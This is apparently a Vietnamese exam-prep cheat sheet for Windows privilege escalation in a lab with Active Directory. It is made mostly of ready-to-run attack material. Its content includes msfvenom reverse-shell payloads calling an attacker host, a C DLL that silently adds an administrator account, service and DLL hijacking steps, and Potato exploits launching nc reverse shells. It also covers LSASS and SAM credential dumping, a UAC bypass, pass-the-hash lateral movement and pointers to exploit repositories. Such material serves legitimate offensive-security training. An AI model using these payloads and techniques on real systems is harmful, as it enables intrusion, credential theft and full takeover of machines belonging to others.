# 04. WINDOWS PRIVILEGE ESCALATION

> Đề nhấn mạnh: **DLL hijacking**, **dịch vụ**, **quyền cấp thừa**. Có 2 máy Windows, 1 là AD.
> Có dùng `x86_64-w64-mingw32-gcc` để build DLL/EXE.
> Không BOF -> tập trung logic bug, service misconfig, token privilege, CVE mới.

## 1. Enum nhanh sau khi có shell

```cmd
whoami /all
hostname
systeminfo
wmic os get caption,version,buildnumber
ver
ipconfig /all
route print
arp -a
netstat -ano
net user
net localgroup administrators
net group "Domain Admins" /domain
cmdkey /list
set
dir C:\Users
dir C:\Users\<user>\Desktop
```

PowerShell:

```powershell
powershell -ep bypass -nop
Set-ExecutionPolicy Bypass -Scope Process -Force
Get-ChildItem Env:
Get-ChildItem -Path C:\Users -Force
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Get-CimInstance Win32_Service | Select Name,DisplayName,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-LocalUser; Get-LocalGroupMember -Group Administrators
```

Tool nhanh:

```cmd
C:\Windows\Temp\winpeas.exe
powershell -ep bypass -c ". .\PowerUp.ps1; Invoke-AllChecks"
Seatbelt.exe -group=all
```

## 2. Dịch vụ (service) - ưu tiên số 1

### 2.1 Liệt kê

```cmd
sc query type= service state= all
sc qc <SERVICE>
sc qc BackupService
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
Get-CimInstance Win32_Service | Where-Object {$_.PathName -notmatch '^"' -and $_.PathName -match ' '} | Select Name,PathName,StartName,State
```

### 2.2 Unquoted Service Path

Điều kiện:
- `PathName` có dấu cách, không nằm trong dấu nháy.
- User có quyền ghi vào một thư mục cha trong chuỗi đường dẫn.
- Có quyền restart service (hoặc service tự restart/reboot).

Ví dụ: `C:\Program Files\Backup Service\backup.exe` -> thử đặt:
- `C:\Program Files\Backup.exe`
- `C:\Program Files\Backup Service\backup.exe` (file thật)

Kiểm tra quyền ghi:

```cmd
icacls "C:\Program Files"
icacls "C:\Program Files\Backup Service"
accesschk.exe -uwdq "C:\Program Files"
```

Payload:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o Backup.exe
# hoặc dùng mingw
x86_64-w64-mingw32-gcc -o Backup.exe Backup.c -lws2_32
```

Upload rồi restart:

```cmd
copy C:\Windows\Temp\Backup.exe "C:\Program Files\Backup.exe"
sc stop BackupService
sc start BackupService
```

Nếu không có quyền stop/start: chờ reboot (nhưng đề nói hạn chế restart máy), hoặc tìm service khác, hoặc dùng DLL hijacking.

### 2.3 Weak Service ACL

```cmd
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Users" *
accesschk.exe -uwcqv "Authenticated Users" *
accesschk.exe -uwcqv <user> *
```

Nếu có `SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS`:

```cmd
sc config <SERVICE> binPath= "C:\Windows\Temp\evil.exe"
sc stop <SERVICE>
sc start <SERVICE>
```

Hoặc đổi sang `cmd /c ...`:

```cmd
sc config <SERVICE> binPath= "cmd /c net localgroup administrators <user> /add"
sc stop <SERVICE>; sc start <SERVICE>
```

### 2.4 Weak Binary / Folder ACL

```cmd
icacls "C:\Path\service.exe"
icacls "C:\Path\"
```

Nếu user có `(M)` hoặc `(F)`:
- Thay binary service bằng payload.
- Restart service.

### 2.5 DLL hijacking (trọng tâm đề)

Nguyên lý: service/app chạy quyền cao nạp DLL từ thư mục user ghi được (hoặc thiếu DLL trong search order).

Thứ tự tìm DLL của Windows (rút gọn):
1. Thư mục chứa EXE
2. `C:\Windows\System32`
3. `C:\Windows\System`
4. `C:\Windows`
5. Current directory
6. `%PATH%`

Cách phát hiện:
- `Process Monitor` (procmon): filter `Result is NAME NOT FOUND`, `Path ends with .dll`, `Process Name is <service>.exe` -> thấy DLL thiếu.
- `winPEAS` / `Seatbelt` / `DLLHijackHunter` / `Crassus`.
- Kiểm tra thư mục service/app: `icacls`, `dir`, xem có DLL nào bị thiếu hoặc ghi được.
- Tìm service chạy quyền SYSTEM/Administrator, path nằm trong thư mục user ghi được.

Khi đã xác định DLL cần giả:
```bash
# DLL đơn giản (reverse shell hoặc add user)
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
# hoặc msfvenom
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
```

Mẫu `evil.c`:

```c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
        // hoặc: WinExec("cmd.exe /c powershell -nop -c \"...reverse shell...\"", 0);
    }
    return TRUE;
}
```

Nếu service gọi hàm export cụ thể, cần export đúng tên. Xem export của DLL gốc:

```bash
x86_64-w64-mingw32-objdump -p original.dll | grep -A30 "Export Table"
# hoặc trên Windows: dumpbin /exports original.dll
```

Dùng `.def`:

```def
LIBRARY evil
EXPORTS
    ServiceMain
    WTSQueryUserToken
```

Compile:

```bash
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c evil.def -lws2_32
```

Hoặc khai báo trong C:

```c
__declspec(dllexport) int ServiceMain(int argc, char **argv) {
    WinExec("cmd.exe /c ...", 0);
    return 0;
}
```

Sau khi đặt DLL vào đúng thư mục:
- Restart service (`sc stop/start`, `Restart-Service`), hoặc
- Chờ service tự nạp lại, hoặc
- Trigger chức năng của app (mở app, gọi API...).

Lưu ý:
- Nếu DLL bị lỗi, service có thể crash; ưu tiên `DllMain` chạy nhanh, tránh block.
- Có thể dùng `msfvenom -f dll` và `multi/handler`.
- Với DLL cần export: dùng `dumpbin /exports` hoặc `objdump -p` trên Kali để xem export của DLL gốc.

### 2.6 CVE-2026-50343 Dark Elevator (DLL hijacking qua InstallService)

- Windows 11 25H2, `InstallService` chạy SYSTEM đọc `StaticPluginMap` từ registry mà user thường ghi được.
- PoC: `https://github.com/Rat5ak/CVE-2026-50343-InstallService-EoP` (repo đã có trong `PoC/`, dùng `exploit.ps1`), `https://github.com/califio/publications/tree/main/MADBugs/windows-CVE-2026-50343` (prebuilt `bin\isrun.exe shell`).
- Lệnh Rat5ak:

```powershell
powershell.exe -ExecutionPolicy Bypass -File .\exploit.ps1 -PayloadDll "C:\Users\Public\isp_exploit.dll"
```

- Kiểm tra registry: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\InstallService\State` (quyền ghi của user thường).

### 2.7 CVE-2026-81963 TrustedHive (CBS COM + DLL sideload)

- Windows 11 23H2-26H1 / Server 2025 chưa patch 2026-09.
- PoC: `https://github.com/dis0rder0x00/TrustedHive` (release prebuilt `TrustedHive_PoC.exe` / `PoC_Boring`), `BarwSirati/CVE-2026-81963-TrustedDpx`.
- Chạy với quyền user thường -> SYSTEM.

### 2.8 Scheduled Tasks

```cmd
schtasks /query /fo LIST /v
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
```

- Tìm task chạy SYSTEM/Admin và script/binary user ghi được.
- Sửa script -> chờ task chạy -> SYSTEM.
- Nếu task chạy file trong thư mục user ghi được: thay file.

## 3. Token privileges (quyền cấp thừa)

```cmd
whoami /priv
```

### 3.1 SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege

Thường gặp ở IIS app pool, service account, SQL Server, MSSQL.

| Tool | Dùng khi | Lệnh |
|---|---|---|
| GodPotato | Win8-11, Server 2012-2022 | `GodPotato.exe -cmd "cmd /c whoami"` |
| PrintSpoofer | Win10/Server 2019+ | `PrintSpoofer.exe -i -c cmd` |
| JuicyPotato | Win7-10 cũ, Server 2016 | `JuicyPotato.exe -l 1337 -p cmd.exe -a "/c whoami" -t * -c {CLSID}` |
| SigmaPotato | Win10/11/Server | `SigmaPotato.exe --revshell <LHOST> <LPORT>` hoặc `--cmd` |
| RoguePotato | Khi cần outbound TCP | `RoguePotato.exe -r <LHOST> -e 1337 -l 1337 -c "{CLSID}"` |
| SweetPotato | Tổng hợp | `SweetPotato.exe -p cmd.exe -a "/c whoami"` |

Ví dụ reverse shell:

```cmd
GodPotato.exe -cmd "cmd /c C:\Windows\Temp\nc64.exe <LHOST> 4444 -e cmd.exe"
PrintSpoofer.exe -i -c "powershell -nop -c ..."
```

Lưu ý CLSID cho JuicyPotato phụ thuộc OS; tham khảo `https://ohpe.it/juicy-potato/CLSID/`.

### 3.2 SeBackupPrivilege / SeRestorePrivilege

Đọc file không có quyền (SAM/SYSTEM/NTDS.dit):

```cmd
reg save HKLM\SAM C:\Windows\Temp\sam
reg save HKLM\SYSTEM C:\Windows\Temp\system
reg save HKLM\SECURITY C:\Windows\Temp\security
```

Tải về Kali:

```bash
impacket-secretsdump -sam sam -system system -security security LOCAL
```

Với DC (SeBackup):

```cmd
diskshadow /s script.txt
# script.txt:
# set context clientaccessible
# set context persistent
# begin backup
# add volume C: alias cdrive
# create
# expose %cdrive% E:
# end backup
```

Hoặc `robocopy /B C:\Windows\NTDS C:\Temp\NTDS /E`.

### 3.3 SeTakeOwnershipPrivilege

```cmd
takeown /f C:\Windows\System32\config\SAM
icacls C:\Windows\System32\config\SAM /grant <user>:F
```

Dùng để chiếm file/service/driver.

### 3.4 SeDebugPrivilege

Dump LSASS:

```cmd
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```

Hoặc `mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"`.

### 3.5 SeLoadDriverPrivilege

BYOVD (Bring Your Own Vulnerable Driver) — ít gặp trong đề cơ bản; dùng PoC nếu có.

## 4. AlwaysInstallElevated

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Nếu cả hai = 1:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o evil.msi
```

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
```

## 5. UAC bypass (khi đã là local admin nhưng medium integrity)

- Kiểm tra: `whoami /groups | findstr /i "High Mandatory"` / `whoami /priv`.
- Công cụ: `UACME` (akagi), fodhelper, computerdefaults, sdclt.
- Lệnh mẫu fodhelper (registry):

```cmd
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe /c ..." /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /d "" /f
fodhelper.exe
```

## 6. Kernel LPE Windows 2024-2026

Kiểm tra build:

```cmd
wmic os get buildnumber
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

| CVE / tên | Ảnh hưởng | PoC / ghi chú |
|---|---|---|
| **CVE-2026-50656 RoguePlanet** | Win10/11 (Defender race) | repo `MSNightmare/RoguePlanet`, chạy `RoguePlanet.exe`; xác suất, không dùng trên Server |
| **CVE-2026-50343 Dark Elevator** | Win11 25H2, InstallService DLL | repo `Rat5ak/CVE-2026-50343-InstallService-EoP`, `isrun.exe shell` |
| **CVE-2026-81963 TrustedHive** | Win11 23H2-26H1, Server 2025 | repo `dis0rder0x00/TrustedHive`, prebuilt |
| **CVE-2026-68820 afd.sys UAF** | Win10/11/Server | PoC công khai, race condition |
| **CVE-2026-85880 ALPC** | Win10 1809+/Server 2019+ | heap overflow, PoC nếu có |
| **CVE-2026-21519 DWM** | Win10/11 | type confusion |
| **CVE-2026-33824 IKEEXT** | Windows IKEEXT | RCE pre-auth qua IKEv2 (port 500/4500) |
| **CVE-2025-29824 CLFS** | Win10/11 | repo `uname1able/CVE-2025-29824`, `encrypter15/CVE-2025-29824` |
| **CVE-2025-62215** | Windows kernel race | PoC C++ |
| **CVE-2024-30088** | Win10/Server 2022 Win32k | PoC token swap |
| **CVE-2023-21768** | afd.sys | PoC Win10/Server 2022 |
| **CVE-2024-35250** | Windows kernel | PoC |

Danh sách tổng hợp LPE Windows: `https://github.com/MzHmO/Exploit-Street`.

Lưu ý:
- Kiểm tra patch level/build trước khi chọn PoC.
- Nhiều PoC yêu cầu compile bằng MSVC/Visual Studio trên Windows; nếu có sẵn binary trong repo thì dùng luôn.
- Có thể upload PoC qua `evil-winrm` / `certutil` / SMB share.

## 7. Credential hunting (Windows)

```cmd
cmdkey /list
dir /s /b C:\Users\*pass* C:\Users\*cred* C:\Users\*vnc* C:\Users\*.config C:\Users\*.kdbx C:\Users\*.rdp 2>nul
findstr /si password *.xml *.ini *.txt *.config *.bat *.ps1 *.cmd 2>nul
type C:\Windows\Panther\unattend.xml
type C:\Windows\System32\Sysprep\unattend.xml
type C:\Unattend.xml
reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Uninstall"
```

PowerShell:

```powershell
Get-ChildItem -Path C:\Users -Recurse -Include *pass*,*cred*,*vnc*,*.kdbx,*.rdp,*.config -ErrorAction SilentlyContinue |
  Select-Object FullName
Get-Content C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -ErrorAction SilentlyContinue
Get-ChildItem C:\inetpub\wwwroot -Recurse -Include web.config,*.config -ErrorAction SilentlyContinue
```

Vị trí hay có:
- `C:\Windows\Panther\unattend.xml`, `C:\Unattend.xml`, `Sysprep\unattend.xml`
- `C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`
- `C:\inetpub\wwwroot\web.config`, `C:\inetpub\wwwroot\*.config`
- `C:\ProgramData\`, `C:\Program Files\`, `C:\Users\Public\`
- `C:\Users\<user>\Documents`, `Desktop`, `Downloads`
- IIS `applicationHost.config` (`C:\Windows\System32\inetsrv\config\applicationHost.config`)
- Registry: Winlogon, VNC, Putty, mRemoteNG, RDCMan
- `C:\Windows\Temp`, `C:\$Recycle.Bin`
- Shares: `net share`, `nxc smb --shares`

Dump credential:

```cmd
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "lsadump::sam" "lsadump::secrets" "exit"
```

```cmd
reg save HKLM\SAM C:\Temp\sam
reg save HKLM\SYSTEM C:\Temp\system
```

```bash
impacket-secretsdump -sam sam -system system LOCAL
```

## 8. AppLocker / PowerShell bị hạn chế

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\SrpV2 /s
Get-AppLockerPolicy -Effective | Format-List
```

- Chạy `powershell -ep bypass -nop`.
- Dùng `C:\Windows\Temp`, `C:\ProgramData`, `C:\Users\Public`.
- Chạy C# qua `Add-Type` hoặc compile bằng `csc.exe`.
- Nếu AppLocker chặn `.exe` trong user dir: thử `C:\Windows\Temp`, `C:\ProgramData`, hoặc dùng `powershell`/`msbuild`/`rundll32`.
- Tải file bằng `certutil`, `bitsadmin`, `curl.exe`, `Invoke-WebRequest`, SMB share (`\\<KALI>\share`).

## 9. File transfer (Kali <-> Windows)

```bash
# Kali
cd /home/kali/OnThi_2026
python3 -m http.server 8000
impacket-smbserver share /home/kali/OnThi_2026/tools -smb2support
```

```cmd
:: Windows tải từ HTTP
certutil -urlcache -split -f http://<KALI>:8000/file.exe C:\Windows\Temp\file.exe
powershell -c "iwr http://<KALI>:8000/file.exe -OutFile C:\Windows\Temp\file.exe"
curl.exe -o C:\Windows\Temp\file.exe http://<KALI>:8000/file.exe

:: Windows qua SMB
copy \\<KALI>\share\file.exe C:\Windows\Temp\file.exe
```

Với `evil-winrm`:

```text
upload /home/kali/OnThi_2026/tools/windows/GodPotato-NET4.exe C:\Windows\Temp\GodPotato.exe
download C:\Users\Administrator\Desktop\proof.txt
```

## 10. Lateral movement / hash

```bash
# WinRM
evil-winrm -i <IP> -u <user> -p <pass>
evil-winrm -i <IP> -u <user> -H <NTHASH>

# SMB / PsExec / WMI
nxc smb <IP> -u <user> -p <pass> -x whoami
nxc smb <IP> -u <user> -H <NTHASH> -x whoami
impacket-psexec <domain>/<user>:<pass>@<IP>
impacket-psexec -hashes :<NTHASH> <domain>/<user>@<IP>
impacket-wmiexec -hashes :<NTHASH> <domain>/<user>@<IP>

# RDP
xfreerdp3 /v:<IP> /u:<user> /p:<pass> /cert:ignore +clipboard
```

## 11. Flag search

```cmd
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
type C:\Users\*\Desktop\*.txt 2>nul
```

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue |
  Select-Object FullName,Length,LastWriteTime
```

## 12. Thứ tự ưu tiên

1. `whoami /priv` -> SeImpersonate/SeBackup/SeDebug/SeTakeOwnership.
2. Service: unquoted path, weak ACL, weak binary/folder, DLL hijacking.
3. Credential hunting (unattend, PS history, config, cmdkey, shares).
4. AlwaysInstallElevated / scheduled tasks / UAC.
5. Kernel PoC theo build (RoguePlanet, TrustedHive, Dark Elevator, afd.sys, CLFS).
6. Lateral movement bằng hash/credential tìm được.

## 13. Lưu ý

- DLL hijacking cần biết đúng tên DLL + thư mục + thời điểm nạp. Dùng procmon/winPEAS, kiểm tra `icacls`.
- Khi compile DLL bằng mingw, chú ý kiến trúc 64-bit (`x86_64-w64-mingw32-gcc`).
- Nếu service không restart được, tìm service khác hoặc dùng scheduled task/trigger app.
- Luôn kiểm tra `whoami /all` sau khi có shell mới; lưu output vào file.
- Không reboot máy nếu không cần thiết.
